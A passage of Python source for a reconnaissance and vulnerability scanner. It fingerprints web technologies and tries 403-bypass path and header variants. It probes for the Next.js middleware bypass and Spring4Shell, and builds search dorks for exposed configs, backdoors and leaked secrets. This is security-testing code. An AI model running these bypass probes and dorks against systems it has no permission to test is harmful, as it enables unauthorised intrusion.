                f"{scheme}://{domain}", timeout=12, allow_redirects=True,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
                                       "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"}
            )
            final_url = resp.url
            break
        except Exception:
            continue
    if not resp:
        return {"error": "cannot connect", "source": "python_fallback"}

    body = resp.text[:100000]
    hdrs = dict(resp.headers)
    hdrs_lower = {k.lower(): v for k, v in hdrs.items()}
    cookies = {c.name: c.value for c in resp.cookies}
    combined = body + str(hdrs)

    detected = {}

    SIGNATURES = _WW_SIGNATURES

    version_patterns = {
        "WordPress":   r'wp-includes/js/wp-embed\.min\.js\?ver=([\d\.]+)',
        "jQuery":      r'jquery[\.\-]([\d\.]+)(?:\.min)?\.js',
        "Bootstrap":   r'bootstrap[\.\-]([\d\.]+)(?:\.min)?\.(?:css|js)',
        "PHP":         r'X-Powered-By.*PHP/([\d\.]+)',
        "React":       r'"version":"([\d\.]+)".*react',
        "Next.js":     r'"version":"([\d\.]+)".*next',
    }

    # Where a pattern is allowed to match. A product name printed in the page
    # text is prose, not proof: a blog comparing CMS platforms, or a hosting
    # company selling them, says "Joomla!" and "Cloudflare" in plain copy. So
    # evidence that only means something as a header or a cookie is scoped to
    # headers and cookies, and never read out of the body.
    #   "h" -> response headers and cookies only
    #   "b" -> response body only
    #   plain string -> either (asset URLs and JS globals, safe in both)
    header_blob = _header_lines(hdrs, cookies)

    def _ww_hit(pattern):
        if isinstance(pattern, tuple):
            scope, pat = pattern
            hay = header_blob if scope == "h" else body
        else:
            hay = combined
            pat = pattern
        return re.search(pat, hay, re.IGNORECASE)

    for cat, techs in SIGNATURES.items():
        found = []
        for name, patterns in techs.items():
            for p in patterns:
                if _ww_hit(p):
                    entry = name
                    # Try to extract version
                    if name in version_patterns:
                        vm = re.search(version_patterns[name], combined, re.IGNORECASE)
                        if vm:
                            entry = f"{name} {vm.group(1)}"
                    found.append(entry)
                    break
        if found:
            detected[cat] = found

    # Pull server/runtime from headers
    srv = hdrs_lower.get("server", "")
    if srv:
        detected.setdefault("Server", []).append(srv)
    pb = hdrs_lower.get("x-powered-by", "")
    if pb:
        detected.setdefault("Runtime", []).append(pb)
    gen = hdrs_lower.get("x-generator", "")
    if gen:
        detected.setdefault("Generator", []).append(gen)

    # Cookie-based hints
    cookie_hints = {
        "PHPSESSID": "PHP Session",
        "JSESSIONID": "Java/Tomcat",
        "ASP.NET_SessionId": "ASP.NET",
        "_rails_session": "Ruby on Rails",
        "laravel_session": "Laravel",
        "django_session": "Django",
        "wordpress_": "WordPress",
        "wp-settings": "WordPress",
    }
    cookie_detected = []
    for ck, hint in cookie_hints.items():
        if any(ck.lower() in c.lower() for c in cookies):
            cookie_detected.append(hint)
    if cookie_detected:
        detected.setdefault("Cookies (hints)", cookie_detected)

    total = sum(len(v) for v in detected.values())
    return {
        "source": "python_fallback",
        "url": final_url,
        "status_code": resp.status_code,
        "total_detected": total,
        "detected": detected,
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: NUCLEI (tool-based)
# ═══════════════════════════════════════════════════════════════

def scan_nuclei(domain):
    """
    Vulnerability Scanner — 130+ built-in template checks.
    No external tools required. Pure HTTP-based detection.
    Covers: exposures, misconfigs, CVEs, CMS, cloud, CI/CD, APIs.
    """
    result = _nuclei_manual_checks(domain)
    # nuclei_installed kept for schema compat — always False (no tool needed)
    result["nuclei_installed"] = False
    return result


def _raw_get(url, headers=None, timeout=6):
    """GET a URL exactly as written: requests/urllib3 would normalise '/./' and '%2e'."""
    s = requests.Session()
    try:
        prep = requests.Request("GET", url.split("?")[0].rsplit("/", 1)[0] + "/x",
                                headers=headers or {}).prepare()
        prep.url = url
        return s.send(prep, timeout=timeout, verify=False, allow_redirects=False)
    finally:
        s.close()


def _bypass_variants(path):
    """Path and header forms that front-end access rules often match differently from the backend."""
    p = path.rstrip("/") or "/"
    trail = "/" if path.endswith("/") and p != "/" else ""
    out = [
        (f"/%2e{p}{trail}", None, "%2e prefix"),
        (f"/.{p}{trail}", None, "/./ prefix"),
        (f"{p}/.{trail}" if not trail else f"{p}/./", None, "trailing /."),
        (f"{p};/", None, "; path parameter"),
        (f"{p}..;/", None, "..; (Tomcat/Spring)"),
        (f"{p}%20{trail}", None, "trailing %20"),
        (f"{p}%09{trail}", None, "trailing %09"),
    ]
    if p.upper() != p:
        out.append((p.upper() + trail, None, "upper case"))
    out.append(("/", {"X-Original-URL": path}, "X-Original-URL header"))
    out.append(("/", {"X-Rewrite-URL": path}, "X-Rewrite-URL header"))
    return out


def _try_403_bypass(base, path, home_fp=None, validate=None):
    """
    A path answered 401/403: do common normalisation tricks reach it anyway?

    A variant counts only if it answers 200, carries the content the path is
    supposed to hold (validate), and the same trick on a random path that
    cannot exist does NOT also answer 200 (a host that answers every odd URL
    with its homepage would otherwise "bypass" everything).
    """
    import random as _rnd, string as _s
    ua = {"User-Agent": DEFAULT_UA}
    rnd_path = "/" + "".join(_rnd.choices(_s.ascii_lowercase, k=12)) + ("/" if path.endswith("/") else "")
    for (vp, vh, label), (cp, ch, _l) in zip(_bypass_variants(path), _bypass_variants(rnd_path)):
        try:
            r = _raw_get(base + vp, {**ua, **(vh or {})})
        except Exception:
            continue
        if r.status_code != 200 or len(r.content or b"") < 20 or _looks_soft_404(r):
            continue
        if validate and not validate(r):
            continue
        try:
            c = _raw_get(base + cp, {**ua, **(ch or {})})
            if c.status_code == 200 and abs(len(c.content) - len(r.content)) <= max(64, len(r.content) * 0.05):
                continue          # the trick returns this for anything: not a bypass
        except Exception:
            pass
        return {"variant": vp, "headers": vh, "technique": label, "status": 200,
                "size": len(r.content), "url": base + vp}
    return None


def _nuclei_manual_checks(domain):
    """
    The vulnerability scanner: every check is a rule now (playbook, exposure
    list, templates, recent CVEs), run once by _run_vuln_rules with one set of
    false-positive guards. Two checks that need several dependent requests
    stay as code (_nuclei_code_checks).
    """
    if not HAS_REQUESTS:
        return {"error": "requests required", "findings": []}

    base_sigs = _catchall_baseline(domain)
    # The site's own brand, from the homepage title. Sites with catch-all
    # routing answer /phpmyadmin/ with their OWN page titled "phpMyAdmin · Site":
    # that is the site echoing the path, not an exposed product.
    _brand = None
    try:
        _hp = requests.get(f"https://{domain}", timeout=8, verify=False, allow_redirects=True,
                           headers={"User-Agent": DEFAULT_UA})
        _brand = _site_brand(domain, _hp)
    except Exception:
        _brand = _site_brand(domain)

    # 403-bypass attempts cost ~20 requests each: at most this many per scan,
    # spent on blocked critical/high exposure paths.
    budget = [_env_int("KUMO_BYPASS_MAX", 15, 0)]
    stats = {}
    try:
        found = _run_vuln_rules(domain, base_sigs, brand=_brand, stats=stats, bypass_budget=budget)
    except Exception:
        found = []

    exposure = [f for f in found if f.get("source") == "exposure_list"]
    rest = [f for f in found if f.get("source") != "exposure_list"]
    # a host answering many paths with the same blocked/odd page is one fact, not many
    exposure = _drop_uniform_findings(exposure)
    # a validated playbook rule beats the plain path-list hit on the same path
    playbook_paths = {f.get("path") for f in rest if f.get("source") == "rule_playbook"}
    exposure = [f for f in exposure if f.get("path") not in playbook_paths]

    try:
        code = _nuclei_code_checks(domain, base_sigs)
    except Exception:
        code = []

    findings = exposure + rest + code
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    findings.sort(key=lambda x: order.get(x.get("severity", "info"), 5))
    counts = {}
    for f in findings:
        counts[f.get("severity", "info")] = counts.get(f.get("severity", "info"), 0) + 1

    return {
        "total": len(findings),
        "severity_counts": counts,
        "findings": findings,
        "rules_run": stats.get("rules", len(_all_vuln_rules())),
        "rule_requests": stats.get("requests"),
        "code_checks": len(_NUCLEI_CODE_CHECKS),
        "exposure_paths": len(EXPOSURE_PATHS),
        "source": "manual_checks",
    }


_NEXT_MW_HEADERS = (
    "middleware:middleware:middleware:middleware:middleware",                 # 15.x (recursion limit)
    "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware",
    "middleware",                                                             # 13.2 to 14.x
    "src/middleware",
    "pages/_middleware",                                                      # 12.x
)
_NEXT_MW_PATHS = ("/dashboard", "/admin", "/account", "/settings", "/profile", "/app", "/api/admin", "/")


def _nextjs_middleware_bypass(base):
    """
    CVE-2025-29927: does x-middleware-subrequest skip the middleware?

    Only paths the middleware visibly guards are tried (a redirect or 401/403
    without the header). A bypass counts only when the header turns that into a
    200, the result is stable when repeated, and the guarded answer comes back
    once the header is dropped. Verified on Next.js 15.2.2 (bypassed) and
    15.5.7 (not).
    """
    if not HAS_REQUESTS:
        return None
    ua = {"User-Agent": DEFAULT_UA}
    for path in _NEXT_MW_PATHS:
        try:
            a = requests.get(base + path, headers=ua, timeout=7, verify=False, allow_redirects=False)
        except Exception:
            continue
        if a.status_code not in (301, 302, 303, 307, 308, 401, 403):
            continue
        for hv in _NEXT_MW_HEADERS:
            try:
                b = requests.get(base + path, headers={**ua, "x-middleware-subrequest": hv},
                                 timeout=7, verify=False, allow_redirects=False)
            except Exception:
                continue
            if b.status_code != 200 or not b.content:
                continue
            try:
                b2 = requests.get(base + path, headers={**ua, "x-middleware-subrequest": hv},
                                  timeout=7, verify=False, allow_redirects=False)
                a2 = requests.get(base + path, headers=ua, timeout=7, verify=False, allow_redirects=False)
            except Exception:
                continue
            if b2.status_code == 200 and a2.status_code == a.status_code:
                return {"path": path, "url": base + path, "header": hv, "before": a.status_code,
                        "after": 200, "size": len(b.content)}
    return None


_NUCLEI_CODE_CHECKS = ("nextjs-middleware-bypass", "spring4shell", "nemesiis", "iis2bleed")


def _nuclei_code_checks(domain, base_sigs=None):
    """
    The checks that are not single-request rules.

    Next.js middleware bypass (CVE-2025-29927): needs the guarded answer, the
    bypassed answer and a repeat of both. Spring4Shell (CVE-2022-22965): one
    request, then a second one for the file it would have written.
    """
    if not HAS_REQUESTS:
        return []
    H = {"User-Agent": DEFAULT_UA, "Accept": "*/*"}
    findings = []
    base, home = None, None
    for sch in ("https", "http"):
        try:
            home = requests.get(f"{sch}://{domain}/", headers=H, timeout=6, verify=False, allow_redirects=False)
            base = f"{sch}://{domain}"
            break
        except Exception:
            continue
    if home is None:
        return findings

    hdr = " ".join(f"{k}: {v}" for k, v in home.headers.items()).lower()
    if "next.js" in hdr or "x-nextjs" in hdr or "/_next/static" in (home.text or "")[:6000]:
        res = _nextjs_middleware_bypass(base)
        if res:
            findings.append({
                "name": "Next.js middleware authorization bypass (CVE-2025-29927)", "severity": "critical",
                "path": res["path"], "url": res["url"], "status": 200, "size": res["size"],
                "description": (f"{res['path']} answers {res['before']} without credentials, but {res['after']} "
                                f"with the internal header x-middleware-subrequest: {res['header'][:60]}. "
                                f"Middleware checks (auth, redirects) can be skipped. Fixed in Next.js 12.3.5, "
                                f"13.5.9, 14.2.25 and 15.2.3 [CVE-2025-29927]"),
                "source": "recent_cve", "cve": "CVE-2025-29927", "rule_id": "nextjs-middleware-bypass"})

    try:
        r = requests.get(base + "/", timeout=6, verify=False, allow_redirects=False,
                         headers={**H, "suffix": "%>//", "c1": "Runtime", "c2": "<%", "DNT": "1"})
        if r.status_code in (200, 400, 500):
            r2 = requests.get(base + "/shell.jsp", headers=H, timeout=6, verify=False, allow_redirects=False)
            if r2.status_code == 200 and not (base_sigs and _is_catchall(r2, base_sigs, "/shell.jsp")) \
                    and not _looks_soft_404(r2):
                findings.append({
                    "name": "Spring4Shell (CVE-2022-22965)", "severity": "critical", "path": "/shell.jsp",
                    "url": base + "/shell.jsp", "status": 200, "size": len(r2.content),
                    "description": "Spring Framework RCE - shell.jsp may have been created [CVE-2022-22965]",
                    "source": "exploit_template", "cve": "CVE-2022-22965", "rule_id": "spring4shell"})
    except Exception:
        pass
    try:
        findings += _iis_december_checks(domain)      # NemesIIS + iis2bleed
    except Exception:
        pass
    return findings


# ═══════════════════════════════════════════════════════════════
# MODULE: DORKS
# ═══════════════════════════════════════════════════════════════

def generate_dorks(domain):
    return {
        "File & Directory Discovery": [
            ("Directory Listings", f'site:{domain} intitle:"index of"'),
            ("Config Files", f'site:{domain} ext:xml | ext:conf | ext:cnf | ext:cfg | ext:ini | ext:env'),
            ("Database Files", f'site:{domain} ext:sql | ext:dbf | ext:mdb'),
            ("Log Files", f'site:{domain} ext:log'),
            ("Backup Files", f'site:{domain} ext:bkf | ext:bkp | ext:bak | ext:old | ext:backup'),
            ("Exposed Documents", f'site:{domain} ext:doc | ext:docx | ext:pdf | ext:rtf | ext:ppt | ext:csv | ext:xls'),
            (".env Files", f'site:{domain} ext:env | inurl:.env'),
            (".git Exposure", f'site:{domain} inurl:".git" intitle:"index of"'),
            ("YAML Configs", f'site:{domain} ext:yml | ext:yaml inurl:config'),
            ("/etc/ Listing", f'site:{domain} intitle:"index of" "/etc/"'),
            ("pom.xml", f'site:{domain} inurl:pom.xml'),
            ("PHP Config", f'site:{domain} inurl:conf.php'),
            ("download.php", f'site:{domain} inurl:download.php'),
        ],
        "WordPress & CMS": [
            ("WordPress Sites", f'site:{domain} inurl:wp-content | inurl:wp-includes'),
            ("WP Login", f'site:{domain} inurl:wp-login.php'),
            ("WP Config Backup", f'site:{domain} inurl:wp-config ext:bak | ext:txt | ext:old'),
            ("WP Debug Log", f'site:{domain} inurl:wp-content/debug.log'),
            ("WP Uploads", f'site:{domain} intitle:"index of" "wp-content/uploads"'),
            ("WP Plugin Vulns", f'site:{domain} inurl:wp-content/plugins/contact-form-7'),
            ("WP xmlrpc.php", f'site:{domain} inurl:xmlrpc.php'),
            ("Drupal Login", f'site:{domain} inurl:user/login intitle:Drupal'),
            ("Joomla DB", f'site:{domain} inurl:joomla/database'),
        ],
        "Database & SQL": [
            ("SQL Errors", f'site:{domain} intext:"sql syntax near" | intext:"Warning: mysql_connect()" | intext:"Warning: pg_connect()"'),
            ("SQL Files", f'site:{domain} ext:sql intext:insert | intext:select'),
            ("MySQL Config", f'site:{domain} ext:cnf intext:password'),
            ("SQL Dumps", f'site:{domain} intitle:"index of" ext:sql | ext:dump'),
            ("MongoDB", f'site:{domain} inurl:mongodb | inurl:27017'),
        ],
        "Auth & Admin": [
            ("Login Pages", f'site:{domain} inurl:login | inurl:signin | inurl:auth'),
            ("Admin Pages", f'site:{domain} inurl:admin | inurl:administrator'),
            ("Admin Portal ASPX", f'site:{domain} inurl:admin.aspx'),
            ("phpMyAdmin", f'site:{domain} inurl:phpmyadmin'),
            ("cPanel", f'site:{domain} inurl:cpanel | inurl:2082 | inurl:2083'),
            ("Admin Backups", f'site:{domain} inurl:admin ext:bak | ext:old'),
        ],
        "Vulnerabilities": [
            ("phpinfo()", f'site:{domain} ext:php intitle:phpinfo "published by the PHP Group"'),
            ("Backdoors/Shells", f'site:{domain} inurl:shell | inurl:backdoor | inurl:wso | inurl:cmd'),
            ("Install/Setup", f'site:{domain} inurl:install | inurl:setup ext:php'),
            ("Open Redirects", f'site:{domain} inurl:url= | inurl:return= | inurl:next= | inurl:redirect='),
            ("Apache Struts", f'site:{domain} ext:action | ext:struts | ext:do'),
            (".htaccess", f'site:{domain} inurl:.htaccess'),
            ("crossdomain.xml", f'site:{domain} inurl:crossdomain.xml'),
            ("File Upload", f'site:{domain} inurl:upload | inurl:file_upload'),
            ("SSRF Params", f'site:{domain} inurl:url= | inurl:uri= | inurl:path= | inurl:src='),
            ("Debug/Trace", f'site:{domain} intext:"stack trace" | intext:"traceback"'),
            ("Server Status", f'site:{domain} inurl:server-status | inurl:server-info'),
            ("GeoServer", f'site:{domain} inurl:geoserver'),
            ("ArcGIS REST", f'site:{domain} inurl:ArcGIS/rest/services'),
        ],
        "API & Config": [
            ("API Endpoints", f'site:{domain} inurl:api | inurl:v1 | inurl:v2 | inurl:graphql'),
            ("Swagger/OpenAPI", f'site:{domain} inurl:swagger | inurl:api-docs'),
            ("JWKS Files", f'site:{domain} inurl:jwks-rsa | inurl:.well-known/jwks'),
            ("docker-compose", f'site:{domain} inurl:docker-compose.yml'),
            ("Firebase Config", f'site:{domain} inurl:firebaseio.com'),
            ("GraphQL", f'site:{domain} inurl:graphiql | inurl:graphql/console'),
            ("JSON-RPC", f'site:{domain} inurl:jsonrpc'),
            ("main.yml", f'site:{domain} inurl:main.yml'),
        ],
        "OSINT & Social": [
            ("Pastebin", f'site:pastebin.com "{domain}"'),
            ("LinkedIn", f'site:linkedin.com employees "{domain}"'),
            ("GitHub Code", f'site:github.com "{domain}"'),
            ("Reddit", f'site:reddit.com "{domain}"'),
            ("StackOverflow", f'site:stackoverflow.com "{domain}"'),
            ("Trello", f'site:trello.com "{domain}"'),
            ("GitHub Secrets", f'site:github.com "{domain}" password | secret | token | api_key'),
        ],
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: OSINT URLS
# ═══════════════════════════════════════════════════════════════

def generate_osint_urls(domain):
    d = quote(domain)
    return {
        "Subdomain & Cert Discovery": [
            ("crt.sh", f"https://crt.sh/?q=%25.{d}"),
            ("DNSDumpster", "https://dnsdumpster.com/"),
            ("SecurityTrails", f"https://securitytrails.com/domain/{d}/dns"),
        ],
        "Threat Intelligence": [
            ("VirusTotal", f"https://www.virustotal.com/gui/domain/{d}"),
            ("AlienVault OTX", f"https://otx.alienvault.com/indicator/domain/{d}"),
            ("URLScan.io", f"https://urlscan.io/search/#{d}"),
            ("AbuseIPDB", f"https://www.abuseipdb.com/check/{d}"),
            ("IBM X-Force", f"https://exchange.xforce.ibmcloud.com/url/{d}"),
            ("Pulsedive", f"https://pulsedive.com/indicator/?ioc={d}"),
            ("ThreatCrowd", f"https://www.threatcrowd.org/domain.php?domain={d}"),
        ],
        "Infrastructure": [
            ("Shodan", f"https://www.shodan.io/search?query={d}"),
            ("Censys Hosts", f"https://platform.censys.io/search?q=%28%22{d}%22%29+and+host.ip%3A+*"),
            ("Censys Certs", f"https://search.censys.io/certificates?q={d}"),
            ("ZoomEye", f"https://www.zoomeye.org/searchResult?q={d}"),
            ("FullHunt", f"https://fullhunt.io/search?query={d}"),
        ],
        "Archive & History": [
            ("Wayback Machine", f"https://web.archive.org/web/*/{d}"),
            ("Wayback URLs", f"https://web.archive.org/cdx/search/cdx?url=*.{d}&output=text&fl=original&collapse=urlkey"),
        ],
        "Bug Bounty": [
            ("OpenBugBounty", f"https://www.openbugbounty.org/search/?search={d}"),
            ("HackerOne", f"https://hackerone.com/directory/programs?query={d}"),
        ],
        "Code & Leaks": [
            ("GitHub Code", f"https://github.com/search?q=%22{d}%22&type=code"),
            ("GitLab", f"https://gitlab.com/search?search={d}"),
            ("Grep.app", f"https://grep.app/search?q={d}"),
            ("IntelX", f"https://intelx.io/?s={d}"),
            ("Pastebin", f"https://www.google.com/search?q=site:pastebin.com+%22{d}%22"),
        ],
        "Email": [
            ("Hunter.io", f"https://hunter.io/try/search/results?domain={d}"),
            ("EmailRep", f"https://emailrep.io/query/{d}"),
        ],
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: SHODAN (free InternetDB — no API key)
# ═══════════════════════════════════════════════════════════════

def scan_shodan(domain):
    """
    Uses Shodan InternetDB (completely free, no API key) to pull:
      - Open ports, hostnames, tags, CPEs, CVEs for the domain's IPs.
    If a Shodan API key is configured (SHODAN_API_KEY env var), also
    queries the full /shodan/host endpoint for richer data.
    """
    import os

    ips = resolve(domain)
    all_v4 = ips.get("v4", [])
    if not all_v4:
        return {"error": "Cannot resolve domain to IPv4"}

    api_key = os.environ.get("SHODAN_API_KEY", "").strip()
    results = {"ips": {}, "summary": {"total_cves": 0, "total_ports": 0, "critical_cves": []}}

    for ip in all_v4[:5]:  # cap at 5 IPs
        ip_data = {"ip": ip, "ports": [], "hostnames": [], "tags": [],
                   "cpes": [], "cves": [], "vulns": [], "os": None,
                   "isp": None, "org": None, "country": None, "api_data": None}

        # --- InternetDB (always free, no key needed) ---
        try:
            r = req(f"https://internetdb.shodan.io/{ip}", timeout=10)
            if r:
                d = r.json()
                ip_data["ports"]     = d.get("ports", [])
                ip_data["hostnames"] = d.get("hostnames", [])
                ip_data["tags"]      = d.get("tags", [])
                ip_data["cpes"]      = d.get("cpes", [])
                raw_cves = d.get("vulns", []) or []
                base_cves = [{"id":c,"cvss":None,"severity":"","summary":"","kev":False}
                             if isinstance(c,str) else c for c in raw_cves]
                ip_data["cves"] = base_cves
                results["summary"]["total_ports"] += len(ip_data["ports"])
                results["summary"]["total_cves"]  += len(base_cves)
                def _enrich_cve(e):
                    cid = e.get("id","")
                    if not cid or e.get("summary"): return e
                    try:
                        r2 = req(f"https://cvedb.shodan.io/cve/{cid}", timeout=5)
                        if r2:
                            j = r2.json()
                            cvss = float(j.get("cvss_v3") or j.get("cvss") or j.get("cvss_v2") or 0)
                            sev = "critical" if cvss>=9 else "high" if cvss>=7 else "medium" if cvss>=4 else "low" if cvss>0 else ""
                            return {"id":cid,"cvss":round(cvss,1),"severity":sev,
                                    "summary":(j.get("summary") or "")[:150],
                                    "kev":bool(j.get("kev")),"epss":round(float(j.get("epss") or 0),4)}
                    except: pass
                    return e
                with concurrent.futures.ThreadPoolExecutor(max_workers=5) as _cx:
                    ip_data["cves"] = list(_cx.map(_enrich_cve, base_cves[:15]))
        except Exception:
            pass

        # --- Full Shodan API (optional, needs SHODAN_API_KEY env var) ---
        if api_key:
            try:
                r2 = req(f"https://api.shodan.io/shodan/host/{ip}?key={api_key}", timeout=15)
                if r2:
                    d2 = r2.json()
                    ip_data["os"]      = d2.get("os")
                    ip_data["isp"]     = d2.get("isp")
                    ip_data["org"]     = d2.get("org")
                    ip_data["country"] = d2.get("country_name")
                    # Enrich CVEs with CVSS scores
                    vulns = d2.get("vulns", {})
                    enriched = []
                    for cve_id, cve_info in vulns.items():
                        cvss = cve_info.get("cvss", 0) or 0
                        enriched.append({
                            "id": cve_id,
                            "cvss": cvss,
                            "summary": cve_info.get("summary", "")[:120],
                            "references": cve_info.get("references", [])[:2],
                        })
                    enriched.sort(key=lambda x: float(x["cvss"] or 0), reverse=True)
                    ip_data["vulns"] = enriched
                    # Banner data — services
                    services = []
                    for item in d2.get("data", []):
                        svc = {
                            "port": item.get("port"),
                            "transport": item.get("transport", "tcp"),
                            "product": item.get("product", ""),
                            "version": item.get("version", ""),
                            "banner": (item.get("data", "") or "")[:100].strip(),
                        }
                        if svc["port"]:
                            services.append(svc)
                    ip_data["api_data"] = {"services": services[:20]}
            except Exception:
                pass

        # Track critical CVEs (CVSS >= 9.0) across all IPs
        for vuln in ip_data.get("vulns", []):
            if float(vuln.get("cvss") or 0) >= 9.0:
                results["summary"]["critical_cves"].append({
                    "ip": ip, "cve": vuln["id"], "cvss": vuln["cvss"]
                })

        ip_data["shodan_host_url"] = f"https://www.shodan.io/host/{ip}"
        results["ips"][ip] = ip_data

    results["api_key_used"] = bool(api_key)
    results["domain"] = domain
    return results


# ═══════════════════════════════════════════════════════════════
# MODULE: CENSYS (free unauthenticated search + deep link)
# ═══════════════════════════════════════════════════════════════

def _censys_host_v3(host):
    """Flatten a Censys Platform v3 host resource into Kumo's ip_data shape."""
    services = []
    for svc in host.get("services") or []:
        sw = svc.get("software") or []
        prod = ""
        if sw and isinstance(sw[0], dict):
            prod = " ".join(x for x in (sw[0].get("vendor"), sw[0].get("product"),
                                        sw[0].get("version")) if x)
        services.append({
            "port": svc.get("port"),
            "transport_protocol": svc.get("transport_protocol", "tcp"),
            "service_name": svc.get("protocol") or svc.get("service_name", ""),
            "product": prod,
        })
    loc = host.get("location") or {}
    asn = host.get("autonomous_system") or {}
    labels = [l.get("value") if isinstance(l, dict) else l for l in (host.get("labels") or [])]
    return {
        "services": services,
        "ports": sorted({s["port"] for s in services if isinstance(s.get("port"), int)}),
        "os": ((host.get("operating_system") or {}).get("product") or ""),
        "country": loc.get("country", ""), "city": loc.get("city", ""),
        "asn": asn.get("asn", ""), "asn_name": asn.get("name", ""),
        "labels": [l for l in labels if l],
        "source": "censys_platform_api",
    }


def _censys_find_cert(hit):
    """Pull a certificate summary out of a v3 search hit, whatever it is wrapped in."""
    stack = [hit]
    while stack:
        cur = stack.pop()
        if isinstance(cur, dict):
            parsed = cur.get("parsed")
            if isinstance(parsed, dict) and ("subject_dn" in parsed or "validity_period" in parsed or "validity" in parsed):
                val = parsed.get("validity_period") or parsed.get("validity") or {}
                return {"common_name": parsed.get("subject_dn", ""), "issuer": parsed.get("issuer_dn", ""),
                        "not_before": str(val.get("not_before") or val.get("start") or "")[:10],
                        "not_after": str(val.get("not_after") or val.get("end") or "")[:10],
                        "names": (cur.get("names") or [])[:20],
                        "fingerprint": (cur.get("fingerprint_sha256") or "")[:16],
                        "source": "censys_platform_api"}
            stack.extend(cur.values())
        elif isinstance(cur, list):
            stack.extend(cur)
    return None


def scan_censys(domain):
    """
    Censys integration — two tiers:

    Tier 1 (always, no key): resolves IPs then scrapes the Censys
    search page for visible metadata + builds deep-link URLs for
    every interesting query (hosts, certs, domain, ASN, etc.)

    Tier 2 (if CENSYS_PAT is set, plus CENSYS_ORG_ID for organisation
    accounts): the Censys Platform API v3 for full structured data: open
    ports, services, software, location, ASN, labels, and certificates.
    CENSYS_API_ID + CENSYS_API_SECRET still drive the legacy Search v2 API
    while Censys keeps it running.
    """
    import os

    ips = resolve(domain)
    all_v4 = ips.get("v4", [])

    pat        = os.environ.get("CENSYS_PAT", "").strip() or os.environ.get("CENSYS_API_TOKEN", "").strip()
    org_id     = os.environ.get("CENSYS_ORG_ID", "").strip()
    api_id     = os.environ.get("CENSYS_API_ID", "").strip()
    api_secret = os.environ.get("CENSYS_API_SECRET", "").strip()
    has_platform = bool(pat)
    has_legacy   = bool(api_id and api_secret) and not has_platform
    has_api      = has_platform or has_legacy

    d = quote(domain)
    results = {
        "domain": domain,
        "ips": all_v4,
        "api_used": has_api,
        "api": "platform-v3" if has_platform else ("legacy-v2" if has_legacy else None),
        "links": {},
        "ip_data": {},
        "certificates": [],
        "summary": {},
    }

    # ── Deep-link URLs (always generated, no key needed) ──
    results["links"] = {
        # platform.censys.io — correct query syntax: ("domain.com") and host.ip: *
        "search_platform":  f"https://platform.censys.io/search?q=%28%22{d}%22%29+and+host.ip%3A+*",
        "hosts_by_ip":      [f"https://search.censys.io/hosts/{ip}" for ip in all_v4[:5]],
        "certificates":     f"https://search.censys.io/certificates?q=parsed.names%3A{d}",
        "subdomains":       f"https://search.censys.io/certificates?q=parsed.names%3A*.{d}",
        "asn_lookup":       f"https://search.censys.io/hosts?q=autonomous_system.name%3A{d}",
    }

    # ── Unauthenticated: try Censys search page for surface-level info ──
    if all_v4:
        for ip in all_v4[:3]:
            try:
                r = req(f"https://internetdb.shodan.io/{ip}", timeout=8)
                # Reuse shodan InternetDB as a quick port/service enrichment
                # since Censys doesn't have a free unauthenticated API endpoint
                if r:
                    d2 = r.json()
                    results["ip_data"][ip] = {
                        "ports": d2.get("ports", []),
                        "hostnames": d2.get("hostnames", []),
                        "cpes": d2.get("cpes", []),
                        "cves": d2.get("vulns", []),
                        "tags": d2.get("tags", []),
                        "source": "internetdb_enrichment",
                    }
            except Exception:
                pass

    # ── crt.sh for certificate data (free, no key) ──
    try:
        r = req(f"https://crt.sh/?q={d}&output=json", timeout=20)
        if r:
            certs = []
            seen = set()
            for entry in r.json()[:50]:
                cn = entry.get("common_name", "")
                issuer = entry.get("issuer_name", "")
                not_before = entry.get("not_before", "")[:10]
                not_after  = entry.get("not_after", "")[:10]
                key = (cn, not_after)
                if key not in seen:
                    seen.add(key)
                    certs.append({
                        "common_name": cn,
                        "issuer": issuer,
                        "not_before": not_before,
                        "not_after": not_after,
                        "id": entry.get("id"),
                    })
            results["certificates"] = certs[:20]
    except Exception:
        pass

    # ── Censys Platform API (optional) ──
    # Legacy Search (search.censys.io, API ID + secret) was deprecated in
    # September 2026 and its API is being decommissioned; new accounts only get
    # Personal Access Tokens. The Platform API takes the PAT as a Bearer token
    # and the organisation ID as X-Organization-ID.
    if has_platform:
        headers = {"Authorization": f"Bearer {pat}",
                   "Accept": "application/vnd.censys.api.v3.host.v1+json"}
        if org_id:
            headers["X-Organization-ID"] = org_id
        for ip in all_v4[:5]:
            try:
                r = requests.get(f"https://api.platform.censys.io/v3/global/asset/host/{ip}",
                                 headers=headers, timeout=15)
                if r is None or r.status_code != 200:
                    if r is not None and r.status_code in (401, 403):
                        results["api_error"] = f"Censys Platform API refused the token (HTTP {r.status_code})"
                    continue
                host = ((r.json() or {}).get("result") or {}).get("resource") or {}
                results["ip_data"][ip] = _censys_host_v3(host)
            except Exception:
                pass
        try:
            sh = dict(headers)
            sh["Accept"] = "application/json"
            sh["Content-Type"] = "application/json"
            rr = requests.post("https://api.platform.censys.io/v3/global/search/query",
                               headers=sh, timeout=20,
                               data=json.dumps({"query": f'cert.names: "{domain}"', "page_size": 25}))
            if rr.status_code == 200:
                for hit in ((rr.json() or {}).get("result") or {}).get("hits", [])[:25]:
                    cert = _censys_find_cert(hit)
                    if cert:
                        results["certificates"].append(cert)
        except Exception:
            pass
    elif has_legacy:
        import base64
        auth = base64.b64encode(f"{api_id}:{api_secret}".encode()).decode()
        headers = {"Authorization": f"Basic {auth}", "Content-Type": "application/json"}
        results["api_note"] = ("Using the legacy Censys Search API (CENSYS_API_ID/SECRET), which "
                               "Censys is decommissioning. Set CENSYS_PAT (and CENSYS_ORG_ID) to "
                               "use the Platform API.")
        for ip in all_v4[:5]:
            try:
                r = req(f"https://search.censys.io/api/v2/hosts/{ip}", headers=headers, timeout=15)
                if r:
                    host = r.json().get("result", {})
                    services = []
                    for svc in host.get("services", []):
                        services.append({
                            "port": svc.get("port"),
                            "transport_protocol": svc.get("transport_protocol", "TCP"),
                            "service_name": svc.get("service_name", ""),
                            "product": svc.get("software", [{}])[0].get("product", "") if svc.get("software") else "",
